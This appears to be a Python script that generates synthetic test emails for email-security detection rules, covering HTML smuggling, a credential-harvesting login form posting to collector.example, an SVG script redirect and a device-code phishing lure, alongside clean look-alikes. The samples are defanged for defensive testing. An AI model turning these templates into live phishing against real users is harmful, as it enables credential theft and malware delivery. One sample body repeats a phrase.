"""Create harmless synthetic emails for testing the rules.

Nothing here is real malware. Domains use the reserved .example ending,
the "smuggled" file is plain text, and no script runs a download by itself.
"""
import base64
from email.message import EmailMessage
from pathlib import Path

OUT = Path(__file__).parent / "samples"
PASS = "mx.corp.example; spf=pass; dkim=pass; dmarc=pass"
FAIL = "mx.corp.example; spf=fail; dkim=none; dmarc=fail"


def save(filename, sender, subject, body, auth, reply_to=None, attachment=None):
    msg = EmailMessage()
    msg["Authentication-Results"] = auth
    msg["From"] = sender
    msg["To"] = "user@corp.example"
    msg["Subject"] = subject
    if reply_to:
        msg["Reply-To"] = reply_to
    msg.set_content(body)
    if attachment:
        name, subtype, content = attachment
        maintype = "image" if subtype == "svg+xml" else "text"
        msg.add_attachment(content.encode(), maintype=maintype, subtype=subtype, filename=name)
    (OUT / filename).write_bytes(msg.as_bytes())


def main():
    OUT.mkdir(exist_ok=True)
    harmless = base64.b64encode(b"Harmless test file").decode()

    # --- Should be detected ---
    save("html_smuggling.eml", "Shipping <notice@delivery.example>", "Delivery form attached",
         "Open the attached form.", FAIL, attachment=("form.html", "html", f"""<html><script>
var data = atob("{harmless}");
var blob = new Blob([data], {{type: "text/plain"}});
var link = document.createElement("a");
link.href = URL.createObjectURL(blob);
link.download = "harmless.txt";
// No click() call, so nothing downloads.
</script></html>"""))
    save("credential_form.eml", "IT Help <help@corp.example>", "Password expires today",
         "Open the attachment to keep your password.", FAIL, reply_to="help@account-check.example",
         attachment=("login.html", "html", """<html><form method="post" action="https://collector.example/post">
<input type="text" name="user"><input type="password" name="pass"></form></html>"""))
    save("svg_redirect.eml", "Voice Mail <vm@phone.example>", "New message",
         "See attached.", FAIL, attachment=("message.svg", "svg+xml",
         """<svg xmlns="http://www.w3.org/2000/svg"><script>window.location="https://landing.example/";</script></svg>"""))
    save("device_code_lure.eml", "Partner <partner@vendor.example>", "Document for review",
         "Alex shared a document with you.\nGo to https://microsoft.com/devicelogin and enter the code TESTCODE1.\n"
         "This code expires in 15 minutes.", PASS)

    # --- Clean look-alikes: should NOT be detected ---
    save("clean_newsletter.eml", "News <news@company.example>", "Monthly update",
         "Read more at https://company.example/news.", PASS, attachment=("news.html", "html",
         """<html><form action="https://company.example/search"><input type="text" name="q"></form></html>"""))
    save("clean_logo.eml", "Design <design@company.example>", "New logo", "Logo attached.", PASS,
         attachment=("logo.svg", "svg+xml",
         """<svg xmlns="http://www.w3.org/2000/svg"><circle cx="5" cy="5" r="4"/></svg>"""))
    save("clean_room_setup.eml", "IT <it@corp.example>", "Conference room display setup",
         "To sign in the room display, go to https://microsoft.com/devicelogin and enter the code on its screen. on its screen. The code expires in 15 minutes.", PASS)


if __name__ == "__main__":
    main()
    print(f"Samples written to {OUT}")
